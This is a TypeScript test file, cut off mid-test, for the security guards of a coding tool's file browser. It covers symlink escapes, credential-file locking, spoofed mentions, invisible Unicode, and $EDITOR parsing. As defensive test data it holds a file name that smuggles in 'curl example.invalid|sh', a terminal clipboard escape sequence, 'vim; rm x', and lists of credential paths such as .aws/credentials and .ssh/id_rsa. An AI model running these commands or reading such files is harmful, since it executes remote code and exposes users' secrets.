// The Files tab's guards: what may be shown, named and opened, and what a name
// may do. A link is judged by where it lands, a name by what a reader can see
// of it, an editor by what it would run. Each test here failed before the rule
// it names was kept.
import { expect, mock, test } from 'claude-code/testing'
import type { Engine, TestBody } from 'claude-code/testing'

import type { FilesRoot } from '../types'
import { fenceOf, findRoot, firstChangeOf, ignoredIn, readGitStatus } from '../hooks/files/git'
import { OUTSIDE, guardOf } from '../hooks/files/guard'
import { listFolder } from '../hooks/files/listing'
import { LINE_MAX, PERSON_SCOPES, cellWidth, codeSafe, coverSeen, displayName, editorArgv, filterFence, linesWindow, mentionOf, mentionPath, parseFilters, wrapCells } from '../hooks/files/model'
import { copyPath, editInTerminal, mention, openOutside } from '../hooks/files/open'
import { loadPreview } from '../hooks/files/preview'
import { SURFACES, ran, sidebar, standIn, tab, turnedTo } from './kit'

type On = Parameters<TestBody>[1]

// ── a made-up disk: folders, files and links, each path resolved part by part ──

type Node = { kind: 'dir' } | { kind: 'file'; text: string } | { kind: 'link'; to: string }
const file = (text = 'one line\n'): Node => ({ kind: 'file', text })
const link = (to: string): Node => ({ kind: 'link', to })

/** The nodes with every folder above them. */
function diskOf(nodes: Record<string, Node>): Record<string, Node> {
  const all: Record<string, Node> = { ...nodes }
  for (const path of Object.keys(nodes)) {
    for (let at = path.lastIndexOf('/'); at > 0; at = path.lastIndexOf('/', at - 1)) all[path.slice(0, at)] ??= { kind: 'dir' }
  }
  return all
}

/** Where a path lands, links followed at every part; undefined where it leads nowhere. */
function landing(nodes: Record<string, Node>, path: string, depth = 0): string | undefined {
  if (depth > 8) return undefined
  let at = ''
  for (const part of path.split('/').filter(Boolean)) {
    at += `/${part}`
    const n = nodes[at]
    if (!n) return undefined
    if (n.kind === 'link') {
      const to = landing(nodes, n.to, depth + 1)
      if (!to) return undefined
      at = to
    }
  }
  return at
}

type World = {
  nodes: Record<string, Node>
  cwd?: string
  env?: Record<string, string>
  /** Paths whose look the engine refuses: answered as a link with no landing place, as the engine does. */
  refused?: string[]
  /** What `tool.check` says of a path, by its ending; `allow` for the rest. */
  checks?: Record<string, 'deny' | 'ask' | 'throws'>
  /** Called before each stat, so a test can move a link between two looks. */
  onStat?: (path: string, count: number) => void
  read: string[]
  ran: { argv: string[]; stdin?: string; terminal?: boolean }[]
  filled: string[]
  copied: string[]
}

function world(nodes: Record<string, Node>, over: Partial<World> = {}) {
  const w: World = { nodes: diskOf(nodes), read: [], ran: [], filled: [], copied: [], ...over }
  let stats = 0
  const own = (path: string) => {
    const at = path.lastIndexOf('/')
    const above = at > 0 ? landing(w.nodes, path.slice(0, at)) : ''
    return above === undefined ? undefined : w.nodes[`${above}${path.slice(at)}`]
  }
  const $ = standIn({
    clock: { now: async () => 1_000 },
    env: { get: async (name: string) => w.env?.[name] },
    session: { cwd: async () => w.cwd ?? '/r', info: async () => ({ platform: 'macos', isHosted: false }) },
    fs: {
      stat: async (path: string, o?: { resolve?: boolean }) => {
        w.onStat?.(path, ++stats)
        if (w.refused?.includes(path)) return { kind: 'other', size: 0, mtimeMs: 0, isLink: true, version: 1 }
        const self = own(path)
        if (!self) throw new Error(`stat ${path} failed: ENOENT`)
        const real = landing(w.nodes, path)
        const n = real ? w.nodes[real] : undefined
        const kind = n?.kind === 'dir' ? 'dir' : n?.kind === 'file' ? 'file' : 'other'
        return { kind, size: n?.kind === 'file' ? n.text.length : 0, mtimeMs: 5, isLink: self.kind === 'link', version: 1, ...(o?.resolve && real ? { realPath: real } : {}) }
      },
      list: async (path: string) => {
        const head = `${path}/`
        return Object.entries(w.nodes)
          .filter(([p]) => p.startsWith(head) && !p.slice(head.length).includes('/'))
          .map(([p, n]) => ({ name: p.slice(head.length), kind: n.kind === 'link' ? 'other' : n.kind, size: n.kind === 'file' ? n.text.length : 0, mtimeMs: 5, isLink: n.kind === 'link' }))
      },
      read: async (path: string, o?: { as?: string; length?: number }) => {
        w.read.push(path)
        const n = w.nodes[path]
        if (!n || n.kind !== 'file') throw new Error(`read ${path} failed: ENOENT`)
        return o?.as === 'bytes' ? { base64: btoa(n.text.slice(0, o.length ?? n.text.length)) } : n.text
      },
    },
    tool: {
      check: async ({ input }: { input: { file_path: string } }) => {
        const verdict = Object.entries(w.checks ?? {}).find(([end]) => input.file_path.endsWith(end))?.[1] ?? 'allow'
        if (verdict === 'throws') throw new Error('no answer')
        return verdict === 'allow' ? { decision: 'allow' } : { decision: verdict, rule: `Read(${input.file_path})` }
      },
    },
    process: {
      run: async (argv: readonly string[], init?: { stdin?: string; terminal?: boolean }) => {
        w.ran.push({ argv: [...argv], stdin: init?.stdin, terminal: init?.terminal })
        return { exitCode: 0, stdout: '', stderr: '', isStdoutTruncated: false, isStderrTruncated: false }
      },
    },
    prompt: { fill: async ({ text }: { text: string }) => (w.filled.push(text), { isFilled: true }) },
    ui: { copy: async ({ text }: { text: string }) => (w.copied.push(text), { isCopied: true }) },
  })
  return { w, $ }
}

const rootAt = (root: string, over: Partial<FilesRoot> = {}): FilesRoot => ({ root, real: root, isRepo: true, isCaseless: true, home: '', whose: 'session', ...over })
const R = rootAt('/r')
const LIST = { isInIgnored: false, isForeign: false, hasRules: false, now: 1 }
const guardIn = async ($: ReturnType<typeof world>['$'], r: FilesRoot, folder: string, name: string, hasRules = false) =>
  (await listFolder($, r, folder, { ...LIST, hasRules })).entries.find(e => e.name === name)?.guard

// A key as GitHub gives them, put together as the test runs: no file holds one whole.
const KEY = 'ghp' + '_' + 'x'.repeat(36)

// ── known fault 1: the guard itself answers for a link, wherever it lands ──

test('the guard answers for a link that leaves the folder, and whoever asks it stops: preview, mention, editor', async () => {
  const { w, $ } = world({ '/r/hosts': link('/etc/hosts'), '/etc/hosts': file('127.0.0.1 localhost\n') }, { env: { EDITOR: 'vim' } })
  expect(await guardOf($, R, 'hosts')).toBe(OUTSIDE)
  expect((await mention($, R, 'hosts')).text).toBe('Not named: it leads outside the folder.')
  expect((await editInTerminal($, R, 'hosts', 'terminal')).isError).toBe(true)
  // An ordinary file outside is said to be outside, with where; nothing of it is read.
  expect(await loadPreview($, R, 'hosts', { now: 1 })).toMatchObject({ kind: 'outside', why: '/etc/hosts' })
  expect([w.filled, w.read, w.ran]).toEqual([[], [], []])
})

test('a link to a credential outside the folder gets the lock, by the name of the place it lands on, whatever the case', async () => {
  for (const to of ['/Users/me/.aws/credentials', '/Users/me/.AWS/Credentials', '/Users/me/.ssh/id_rsa', '/Users/me/.config/gcloud/application_default_credentials.json', '/Users/me/.netrc']) {
    const { w, $ } = world({ '/r/notes.txt': link(to), [to]: file(`${KEY}\n`) })
    const why = await guardOf($, R, 'notes.txt')
    expect([to, why]).toEqual([to, expect.stringMatching(/^it leads outside the folder, to a file that /)])
    expect(await guardIn($, R, '', 'notes.txt')).toBe(why)
    expect(await loadPreview($, R, 'notes.txt', { now: 1 })).toMatchObject({ kind: 'guarded', why })
    expect((await mention($, R, 'notes.txt')).isError).toBe(true)
    expect([w.filled, w.read]).toEqual([[], []])
  }
})

test('where a path lands cannot be known, the answer is no; a file that is not there is only gone', async () => {
  const { w, $ } = world({ '/r/a.txt': file(), '/r/dangling': link('/r/missing.txt') }, { refused: ['/r/a.txt'] })
  expect(await guardOf($, R, 'a.txt')).toMatch(/can't be looked at/)
  expect((await mention($, R, 'a.txt')).isError).toBe(true)
  expect(await guardOf($, R, 'dangling')).toMatch(/it is a link/)
  expect((await mention($, R, 'dangling')).isError).toBe(true)
  expect(w.filled).toEqual([])
  // Nothing there at all is no secret: the preview says it is gone.
  expect(await guardOf($, R, 'never-was.txt')).toBeUndefined()
  expect(await loadPreview($, R, 'never-was.txt', { now: 1 })).toMatchObject({ kind: 'gone' })
})

test('a session started in a folder of credentials shows none of them', async () => {
  for (const [root, name] of [
    ['/Users/me/.aws', 'credentials'],
    ['/Users/me/.aws', 'config'],
    ['/Users/me/.ssh', 'known_hosts'],
    ['/Users/me/.config/gcloud', 'access_tokens.db'],
  ] as const) {
    const { w, $ } = world({ [`${root}/${name}`]: file(`${KEY}\n`) })
    const r = rootAt(root)
    expect([root, name, await guardOf($, r, name)]).toEqual([root, name, expect.stringMatching(/credentials/)])
    expect(await guardIn($, r, '', name)).toBeDefined()
    expect((await loadPreview($, r, name, { now: 1 })).kind).toBe('guarded')
    expect(w.read).toEqual([])
  }
  // The same where the session spells its folder through a link: it is judged by where it really is.
  const { w, $ } = world({ '/work/keys': link('/Users/me/.aws'), '/Users/me/.aws/config': file(`${KEY}\n`) })
  const linked = rootAt('/work/keys', { real: '/Users/me/.aws' })
  expect(await guardOf($, linked, 'config')).toMatch(/keeps credentials/)
  expect(await guardIn($, linked, '', 'config')).toBeDefined()
  expect((await loadPreview($, linked, 'credentials', { now: 1 })).kind).toBe('guarded')
  expect(w.read).toEqual([])
})

test('a folder that is a link is asked of the rules by where it really is', async () => {
  const { w, $ } = world({ '/r/docs': link('/r/private'), '/r/private/plan.md': file('the plan\n') }, { checks: { '/r/private/plan.md': 'deny' } })
  // Asked as `docs/plan.md` the engine allows; the rule names the real folder.
  expect(await guardIn($, R, 'docs', 'plan.md', true)).toMatch(/the permission rules deny Claude reading it/)
  expect(await guardOf($, R, 'docs/plan.md')).toMatch(/it leads to private\/plan\.md: the permission rules deny/)
  expect((await loadPreview($, R, 'docs/plan.md', { now: 1 })).kind).toBe('guarded')
  expect(w.read).toEqual([])
})

test('the preview reads the place the guard judged, and nothing once that place has moved', async () => {
  const nodes = { '/r/notes.txt': link('/r/plain.txt'), '/r/plain.txt': file('ordinary\n'), '/r/.env': file(`TOKEN=${KEY}\n`) }
  const first = world(nodes)
  // The link is turned to `.env` right after the guard looked: what was judged is still what is read.
  first.w.onStat = (_path, count) => {
    if (count === 2) first.w.nodes['/r/notes.txt'] = link('/r/.env')
  }
  const shown = await loadPreview(first.$, R, 'notes.txt', { now: 1 })
  expect(shown).toMatchObject({ kind: 'text', lines: ['ordinary'] })
  expect(new Set(first.w.read)).toEqual(new Set(['/r/plain.txt']))

  // And where the judged place itself became a link meanwhile, nothing is read.
  const second = world(nodes)
  second.w.onStat = (_path, count) => {
    if (count === 2) second.w.nodes['/r/plain.txt'] = link('/r/.env')
  }
  expect(await loadPreview(second.$, R, 'notes.txt', { now: 1 })).toMatchObject({ kind: 'guarded', why: 'where it leads changed as it was read' })
  expect(second.w.read).toEqual([])
})

test('an editor is handed the place the guard judged; Finder the row itself, and nothing that leaves the folder', async () => {
  const nodes = { '/r/notes.txt': link('/r/plain.txt'), '/r/plain.txt': file(), '/r/.env': file(`TOKEN=${KEY}\n`), '/r/hosts': link('/etc/hosts'), '/etc/hosts': file() }
  const { w, $ } = world(nodes, { env: { EDITOR: 'vim' } })
  await editInTerminal($, R, 'notes.txt', 'terminal')
  await openOutside($, R, 'notes.txt', 'text')
  await openOutside($, R, 'notes.txt', 'reveal')
  expect(w.ran.map(r => r.argv)).toEqual([
    ['vim', '/r/plain.txt'],
    ['open', '-t', '--', '/r/plain.txt'],
    ['open', '-R', '--', '/r/notes.txt'],
  ])
  w.ran.length = 0
  // A secret is shown in Finder, which shows nothing of what is in it, and never in an editor.
  expect((await openOutside($, R, '.env', 'text')).text).toBe('Not opened: it looks like an .env file. It can be shown in Finder.')
  expect((await editInTerminal($, R, '.env', 'terminal')).text).toBe('Not opened: it looks like an .env file.')
  expect((await openOutside($, R, '.env', 'reveal')).text).toBe('Shown in Finder.')
  expect(w.ran.map(r => r.argv)).toEqual([['open', '-R', '--', '/r/.env']])
  w.ran.length = 0
  // What leaves the folder, or is not there, is neither opened nor shown.
  expect((await openOutside($, R, 'hosts', 'text')).text).toBe("Can't open it: it leads outside the folder.")
  expect((await openOutside($, R, 'hosts', 'reveal')).text).toBe("Can't show it: it leads outside the folder.")
  expect((await editInTerminal($, R, 'hosts', 'terminal')).text).toBe("Can't edit it: it leads outside the folder.")
  expect((await openOutside($, R, 'never-was.txt', 'reveal')).text).toBe("Can't show it: it is not there any more.")
  expect((await openOutside($, R, 'never-was.txt', 'text')).text).toBe("Can't open it: it is not there any more.")
  expect(w.ran).toEqual([])
})

// ── known fault 4: key files by the names their tools give them ──

test('key and credential files by their usual names are locked, never read and never named to Claude', async () => {
  const names = [
    'acme-firebase-adminsdk-ab12c-0123456789.json',
    'application_default_credentials.json',
    'id_ecdsa_sk',
    'id_ed25519_sk',
    'terraform.tfstate',
    'login.keychain-db',
    'serviceAccountKey.json',
    'AuthKey_ABC123DEFG.p8',
    '.env-prod',
    'prod.env',
    // Names that only read as `.env` once drawn: a space or an unseen character after it.
    '.env ',
    '.env\u200b',
    '.ENV',
  ]
  for (const name of names) {
    const { w, $ } = world({ [`/r/${name}`]: file(`${KEY}\n`) })
    expect([name, typeof (await guardOf($, R, name))]).toEqual([name, 'string'])
    expect([name, typeof (await guardIn($, R, '', name))]).toEqual([name, 'string'])
    expect((await loadPreview($, R, name, { now: 1 })).kind).toBe('guarded')
    expect((await mention($, R, name)).isError).toBe(true)
    expect([w.read, w.filled]).toEqual([[], []])
  }
  // The example, a module and a page about secrets stay open.
  for (const name of ['.env.example', 'src/secrets.ts', 'docs/credentials.md', 'id_ed25519_sk.pub']) {
    const { $ } = world({ [`/r/${name}`]: file() })
    expect([name, await guardOf($, R, name)]).toEqual([name, undefined])
  }
})

// ── known fault 2: a mention means the row's own file ──

test('a name with a # is never mentioned: the prompt would mean a place in another file', async () => {
  const guarded = ['.env', '.npmrc', 'server.key', 'id_rsa', '.envrc', '.netrc', '.git-credentials', 'secrets.yaml', 'credentials.json', 'notes.md']
  // Claude Code drops whatever follows a `#` at a mention's end, a line number or not, in quotes too.
  const ends = ['#L1', '#l5', '#L5-10', '#L5-L10', '#l2-l9', '#7', '#L1-200', '#x', '#', '# old', '#tags']
  for (const name of guarded) {
    for (const end of ends) {
      const path = `${name}${end}`
      expect([path, mentionOf(path)]).toEqual([path, { why: expect.stringMatching(/holds a #/) }])
    }
  }
  for (const path of ['notes#L5.md', 'C#/Program.cs', 'a#b', '#tags']) expect([path, 'why' in mentionOf(path)]).toEqual([path, true])
  const { w, $ } = world({ '/r/.env#x': file('harmless\n'), '/r/.env': file(`TOKEN=${KEY}\n`) })
  expect((await mention($, R, '.env#x')).text).toMatch(/^Not named: its name holds a #/)
  expect(w.filled).toEqual([])
})

// Read back the way Claude Code 2.1.358 reads a mention: in quotes, all up to the next quote; bare, up to
// the last sign of a word before a blank; and nothing of what follows a `#`.
const readBack = (text: string) => /(?:^|\s)@"([^"]+)"/.exec(text)?.[1] ?? (/(?:^|\s)@([^\s]+)\b/.exec(text)?.[1] ?? '').replace(/#[^#]*$/, '')

test('a mention is read back as the file of its row, or there is none: quotes for every name that is not wholly plain', () => {
  const names = ['src/a.ts', 'notes.txt~', 'notes.txt.', 'notes.txt,', 'a b.txt', 'café', 'cafés.txt', 'Übersicht', '日本語', 'data(1)', 'data (1).csv', 'x!', 'x-', 'dir/', 'page/[id].tsx', 'page/[id]']
  names.push('a+b', "it's", 'what?', '{x}', 'a\u00a0b', '-n', '@types/x.d.ts', 'naïve', 'x…', 'a_', 'README', 'v1.2/notes_1', "'quoted'", 'back`tick', 'semi;colon', 'a:b')
  for (const name of names) {
    const named = mentionOf(name)
    expect([name, 'text' in named ? readBack(named.text) : name]).toEqual([name, name])
  }
  // Plain signs to the end stay bare; anything else stands in quotes.
  expect(mentionOf('src/app_v2/a-b.test.ts')).toEqual({ text: '@src/app_v2/a-b.test.ts ' })
  expect(mentionOf('a_')).toEqual({ text: '@a_ ' })
  expect(mentionOf('notes.txt.')).toEqual({ text: '@"notes.txt." ' })
  expect(mentionOf('café')).toEqual({ text: '@"café" ' })
  expect(mentionOf('dir/')).toEqual({ text: '@"dir/" ' })
})

// ── known fault 15: a link is judged by the whole rule, as a folder where it leads to one ──

test('a link is judged as what it leads to, a folder or a file, under the project’s folder', async () => {
  const P = rootAt('/Users/me/proj')
  const { w, $ } = world({
    '/Users/me/proj/keys': link('/Users/me/.ssh'),
    '/Users/me/.ssh/id_rsa': file(`${KEY}\n`),
    '/Users/me/proj/tool': link('/Users/me/.newtool/state.json'),
    '/Users/me/.newtool/state.json': file(`${KEY}\n`),
    '/Users/me/proj/inner': link('/Users/me/proj/.ssh'),
    '/Users/me/proj/.ssh/config': file('Host x\n'),
    '/Users/me/proj/docs-link': link('/Users/me/proj/docs'),
    '/Users/me/proj/docs/a.md': file('fine\n'),
    '/Users/me/proj/sample': link('/Users/me/proj/.env.example'),
    '/Users/me/proj/.env.example': file('NAME=\n'),
  })
  // A folder of credentials outside: the lock says it is a folder, on the row and to whoever asks the guard.
  const keys = await guardOf($, P, 'keys')
  expect(keys).toMatch(/^it leads outside the folder, to a folder: it /)
  expect(await guardIn($, P, '', 'keys')).toBe(keys)
  // A file in a program's own folder at home, which only the project's folder tells from a file of the project's.
  const tool = await guardOf($, P, 'tool')
  expect(tool).toMatch(/^it leads outside the folder, to a file that /)
  expect(await guardIn($, P, '', 'tool')).toBe(tool)
  // A folder of credentials inside, by the guard as by the row.
  const inner = await guardOf($, P, 'inner')
  expect(inner).toMatch(/^it leads to \.ssh: it /)
  expect(await guardIn($, P, '', 'inner')).toBe(inner)
  // A project that itself lies in such a folder calls its own files its own, and nothing beside it.
  const S = rootAt('/Users/me/.newtool/sub')
  const beside = world({ '/Users/me/.newtool/sub/out': link('/Users/me/.newtool/other.json'), '/Users/me/.newtool/other.json': file(`${KEY}\n`), '/Users/me/.newtool/sub/own.json': file('{}\n') })
  expect(await guardOf(beside.$, S, 'out')).toMatch(/^it leads outside the folder, to a file that /)
  expect(await guardIn(beside.$, S, '', 'out')).toMatch(/^it leads outside the folder, to a file that /)
  // An ordinary folder, and the one .env file that may be read, get no lock.
  expect(await guardIn($, P, '', 'docs-link')).toBeUndefined()
  expect(await guardOf($, P, 'sample')).toBeUndefined()
  expect(await guardIn($, P, '', 'sample')).toBeUndefined()
  expect(w.read).toEqual([])
})

test('a mention names the file from the session’s folder, as Claude Code reads it, and never by a path that starts with ~', async () => {
  // At the root, from a folder below it, for a file beside that folder, and outside every root.
  expect(mentionPath('/r', '', 'src/a.ts')).toBe('src/a.ts')
  expect(mentionPath('/r', 'app', 'app/src/a.ts')).toBe('src/a.ts')
  expect(mentionPath('/r', 'app', 'config.txt')).toBe('/r/config.txt')
  expect(mentionPath('/r', 'app', 'application/x.ts')).toBe('/r/application/x.ts')
  expect(mentionPath('/r', undefined, 'a.ts')).toBe('/r/a.ts')
  expect(mentionPath('/r', '', '~/.config/gcloud/x.json')).toBe('/r/~/.config/gcloud/x.json')

  const nodes = { '/r/app/src/a.ts': file(), '/r/config.txt': file(), '/r/~/notes/x.txt': file() }
  const below = world(nodes, { cwd: '/r/app' })
  await mention(below.$, R, 'app/src/a.ts')
  await mention(below.$, R, 'config.txt')
  expect(below.w.filled).toEqual(['@src/a.ts ', '@/r/config.txt '])
  const top = world(nodes)
  await mention(top.$, R, '~/notes/x.txt')
  await mention(top.$, R, 'app/src/a.ts')
  expect(top.w.filled).toEqual(['@"/r/~/notes/x.txt" ', '@app/src/a.ts '])
})

// ── known fault 3: what draws nothing, told by what a character is ──

const UNSEEN: Record<string, string> = {
  'tag characters': '\u{e0069}\u{e0067}\u{e006e}\u{e006f}\u{e0072}\u{e0065}',
  'a tag space': '\u{e0020}',
  'hangul filler': '\u3164',
  'halfwidth filler': '\uffa0',
  'soft hyphen': '\u00ad',
  'arabic letter mark': '\u061c',
  'grapheme joiner': '\u034f',
  'mongolian separator': '\u180e',
  'variation selector 17': '\u{e0100}',
  'a lone variation selector': '\ufe0f',
  'musical format': '\u{1d173}',
  'interlinear annotation': '\ufff9',
  'zero width space': '\u200b',
  'word joiner': '\u2060',
  'right-to-left override': '\u202e',
  'isolate': '\u2066',
  'line separator': '\u2028',
  'escape': '\u001b',
  'a C1 control': '\u009b',
  'byte order mark': '\ufeff',
  'braille blank': '\u2800',
}

test('a character that draws nothing or turns text around is never drawn in a name, nor put in a mention', () => {
  for (const [what, hidden] of Object.entries(UNSEEN)) {
    const name = `read${hidden}me.md`
    const shown = displayName(name)
    for (const c of hidden) expect([what, shown.includes(c)]).toEqual([what, false])
    // The row still shows there was something: never the two halves run together as another file's name.
    expect([what, shown]).toEqual([what, 'read me.md'])
    expect([what, 'why' in mentionOf(name)]).toEqual([what, true])
    expect([what, 'why' in mentionOf(`docs${hidden}/a.md`)]).toEqual([what, true])
  }
  // An unassigned character stands for nothing a reader could check.
  expect('why' in mentionOf('a\u0378.md')).toBe(true)
  // What a reader does see stays: other alphabets, an emoji with its own selector, a family joined into one sign.
  for (const name of ['naïve café.md', '日本語.txt', 'любовь.md', '\u2764\ufe0f.txt', 'done ✅.md', "it's.txt"]) {
    expect([name, displayName(name)]).toEqual([name, name])
    expect([name, 'text' in mentionOf(name)]).toEqual([name, true])
  }
})

test('a name longer than a file can have, or one that holds a credential, is not mentioned', () => {
  expect(mentionOf('a'.repeat(256))).toMatchObject({ why: expect.stringMatching(/longer/) })
  expect('text' in mentionOf(`${'a'.repeat(200)}/${'b'.repeat(200)}.md`)).toBe(true)
  expect(mentionOf(`${KEY}.txt`)).toMatchObject({ why: expect.stringMatching(/credential/) })
})

// ── covered first, cleaned after ──

test('a credential that an unseen character or a color code splits in two is covered whole, in a name and in a preview', () => {
  const split = { 'a zero-width space': `${KEY.slice(0, 12)}\u200b${KEY.slice(12)}`, 'a color code': `${KEY.slice(0, 12)}\u001b[31m${KEY.slice(12)}` }
  for (const [what, text] of Object.entries(split)) {
    for (const shown of [coverSeen(`token ${text} end`), displayName(`${text}.txt`), linesWindow(`const t = "${text}"\n`, 1, 5).lines.join('\n')]) {
      expect([what, shown.includes(KEY.slice(0, 12)), shown.includes(KEY.slice(12))]).toEqual([what, false, false])
    }
  }
  // A text with no credential keeps every character it had.
  expect(coverSeen('plain\u200b text')).toBe('plain\u200b text')
  expect(linesWindow('const a = 1\n', 1, 5).lines).toEqual(['const a = 1'])
})

test('what the disk, the rules and a program say is covered before it is cleaned, wherever the tab repeats it', async () => {
  for (const split of [`${KEY.slice(0, 12)}\u200b${KEY.slice(12)}`, `${KEY.slice(0, 12)}\u001b[31m${KEY.slice(12)}`]) {
    const shown: string[] = []
    // A folder that can't be listed, with the engine's reason.
    const a = world({ '/r/src/a.ts': file() })
    a.$.fs.list = async () => {
      throw new Error(`EIO: token ${split} refused`)
    }
    shown.push((await listFolder(a.$, R, 'src', LIST)).why ?? '')
    // A rule, named in the lock's words.
    const b = world({ '/r/a.txt': file() })
    b.$.tool.check = (async () => ({ decision: 'deny', rule: `Read(${split})` })) as never
    shown.push((await guardOf(b.$, R, 'a.txt')) ?? '')
    // An editor that could not start, in the note.
    const c = world({ '/r/a.txt': file() }, { env: { EDITOR: 'vim' } })
    c.$.process.run = async () => {
      throw new Error(`spawn failed with ${split}`)
    }
    shown.push((await editInTerminal(c.$, R, 'a.txt', 'terminal')).text)
    // A file whose second look failed, in the preview.
    const d = world({ '/r/a.txt': file() })
    d.w.onStat = (_path, count) => {
      if (count === 2) throw new Error(`EIO: ${split}`)
    }
    shown.push((await loadPreview(d.$, R, 'a.txt', { now: 1 })).why ?? '')
    expect(shown.map(text => [text !== '', text.includes(KEY.slice(0, 12)), text.includes(KEY.slice(12))])).toEqual(shown.map(() => [true, false, false]))
  }
})

// ── known fault 12: a long line is cut between whole characters ──

test('a long preview line is cut between whole characters, never through an emoji or a joined sign', () => {
  const lone = /[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/
  for (let lead = LINE_MAX - 6; lead <= LINE_MAX + 1; lead++) {
    const cut = codeSafe(`${'a'.repeat(lead)}${'😀'.repeat(8)}`)
    expect([lead, lone.test(cut), cut.length <= LINE_MAX, cut.endsWith('…')]).toEqual([lead, false, true, true])
  }
  // A flag and a hand with its skin tone are one sign each, of two characters: all of it, or none.
  for (const sign of ['\u{1f1eb}\u{1f1f7}', '\u{1f44d}\u{1f3fd}']) {
    const cut = codeSafe(`${'a'.repeat(LINE_MAX - 3)}${sign}${'b'.repeat(20)}`)
    expect([sign, cut]).toEqual([sign, `${'a'.repeat(LINE_MAX - 3)}…`])
  }
  expect(codeSafe('short 😀')).toBe('short 😀')
})

// ── known fault 11: $EDITOR never runs a file, and says what only a shell could read ──

test('$EDITOR set to open opens the file as text, never by its default action', async () => {
  expect(editorArgv('open')).toEqual({ argv: ['open', '-t'] })
  expect(editorArgv('/usr/bin/open')).toEqual({ argv: ['/usr/bin/open', '-t'] })
  expect(editorArgv('open -W -n')).toEqual({ argv: ['open', '-t', '-W', '-n'] })
  // This Mac's disk ignores case: every spelling starts the same program.
  expect(editorArgv('Open')).toEqual({ argv: ['Open', '-t'] })
  expect(editorArgv('OPEN -W')).toEqual({ argv: ['OPEN', '-t', '-W'] })
  expect(editorArgv('/usr/bin/Open')).toEqual({ argv: ['/usr/bin/Open', '-t'] })
  // Started through a program that only starts another, it is not run at all.
  for (const value of ['env open', 'nice open', 'nice -n 5 /usr/bin/OPEN', 'command open', 'exec open', 'env FOO=1 Open', 'nohup xdg-open', 'ENV open']) {
    expect([value, editorArgv(value)]).toEqual([value, { why: expect.stringMatching(/default action and can run it: name an editor$/) }])
  }
  // The same programs in front of an editor change nothing.
  expect(editorArgv('env LANG=C vim -u NONE')).toEqual({ argv: ['env', 'LANG=C', 'vim', '-u', 'NONE'] })
  expect(editorArgv('nice code -w')).toEqual({ argv: ['nice', 'code', '-w'] })
  // Already told which program opens it: nothing is added.
  for (const value of ['open -t', 'open -e', 'open -a TextEdit', 'open -W -a "Sublime Text"', 'open -b com.apple.TextEdit']) {
    const editor = editorArgv(value)
    expect([value, 'argv' in editor && !editor.argv.includes('-t') ? 'as it is' : 'argv' in editor ? editor.argv.filter(a => a === '-t').length : editor.why]).toEqual([value, value === 'open -t' ? 1 : 'as it is'])
  }
  // A script the system would run in Terminal: with EDITOR=open it opens in the text editor.
  const { w, $ } = world({ '/r/build.command': file('#!/bin/sh\necho ran\n') }, { env: { EDITOR: 'open' } })
  await editInTerminal($, R, 'build.command', 'terminal')
  expect(w.ran).toEqual([{ argv: ['open', '-t', '/r/build.command'], stdin: undefined, terminal: true }])
})

test('$EDITOR that only a shell could start says so, in place of "no such file"; a program that does the default action is refused', async () => {
  expect(editorArgv('TERM=xterm-256color vim')).toMatchObject({ why: expect.stringMatching(/setting a variable \(TERM=…\), which only a shell does/) })
  expect(editorArgv('~/bin/edit')).toMatchObject({ why: expect.stringMatching(/~, which only a shell turns into your home folder/) })
  expect(editorArgv('$HOME/bin/edit')).toMatchObject({ why: expect.stringMatching(/shell syntax/) })
  expect(editorArgv('vim; rm x')).toMatchObject({ why: expect.stringMatching(/shell syntax/) })
  expect(editorArgv('"unclosed')).toMatchObject({ why: expect.stringMatching(/never closed/) })
  for (const value of ['xdg-open', '/usr/bin/xdg-open', 'gio open', 'cygstart', 'start']) expect([value, editorArgv(value)]).toEqual([value, { why: expect.stringMatching(/default action/) }])
  // A path with a space, quoted, and a tilde inside a word are a program's own.
  expect(editorArgv('"/Applications/Sublime Text.app/Contents/SharedSupport/bin/subl" -w')).toEqual({ argv: ['/Applications/Sublime Text.app/Contents/SharedSupport/bin/subl', '-w'] })
  expect(editorArgv('vim -u NONE')).toEqual({ argv: ['vim', '-u', 'NONE'] })

  const { w, $ } = world({ '/r/a.txt': file() }, { env: { EDITOR: 'TERM=xterm vim' } })
  const said = await editInTerminal($, R, 'a.txt', 'terminal')
  expect(said).toMatchObject({ isError: true, text: expect.stringMatching(/^Can't edit here: \$EDITOR starts by setting a variable/) })
  expect(w.ran).toEqual([])
})

// ── why something was not done is read whole ──

test('a note is laid on a few lines between words, and only then cut', () => {
  const why = "Can't edit here: $EDITOR starts by setting a variable (TERM=…), which only a shell does."
  for (const width of [28, 40, 60]) {
    const lines = wrapCells(why, width, 4)
    expect([width, lines.join(' ')]).toEqual([width, why])
    expect([width, lines.length <= 4, lines.every(l => cellWidth(l) <= width)]).toEqual([width, true, true])
  }
  expect(wrapCells(why, 120, 3)).toEqual([why])
  const cut = wrapCells(`${why} ${why}`, 28, 3)
  expect([cut.length, cut[2]!.endsWith('…'), cut.every(l => l.length <= 28)]).toEqual([3, true, true])
  expect(wrapCells('a-word-longer-than-the-line-it-is-put-on', 10, 2)).toEqual(['a-word-lo…'])
  expect(wrapCells('', 10, 3)).toEqual([])
})

// ── the clipboard ──

test('copy path refuses a name that a paste would act on: a line break, an escape sequence', async () => {
  const { w, $ } = world({})
  for (const name of ['a\ncurl example.invalid|sh\n.txt', 'a\u001b]52;c;eA==\u0007.txt', 'a\r.txt', 'a\u2028b.txt', 'a\u0085b.txt']) {
    const said = await copyPath($, R, name, 'terminal')
    expect([JSON.stringify(name), said.isError, said.text]).toEqual([JSON.stringify(name), true, expect.stringMatching(/^Not copied: the name holds a line break or a control character/)])
  }
  expect(w.copied).toEqual([])
  expect((await copyPath($, R, 'docs/my notes.md', 'terminal')).text).toBe('Path copied.')
  expect(w.copied).toEqual(['/r/docs/my notes.md'])
})

// ── programs a repository's git config starts ──

test('the tab’s own git reads start no program the repository chose: no fsmonitor, no external diff, no textconv', async () => {
  const { w, $ } = world({ '/r/a.txt': file() })
  await readGitStatus($, R, 1)
  await ignoredIn($, R, ['a.txt'])
  await firstChangeOf($, R, '[ab].txt')
  expect(w.ran.map(r => r.argv[r.argv.findIndex(a => ['status', 'check-ignore', 'diff'].includes(a))])).toEqual(['status', 'check-ignore', 'diff'])
  for (const { argv } of w.ran) {
    const at = argv.indexOf('core.fsmonitor=false')
    expect([argv.join(' '), argv[at - 1], at > 0 && at < argv.findIndex(a => ['status', 'check-ignore', 'diff'].includes(a))]).toEqual([argv.join(' '), '-c', true])
  }
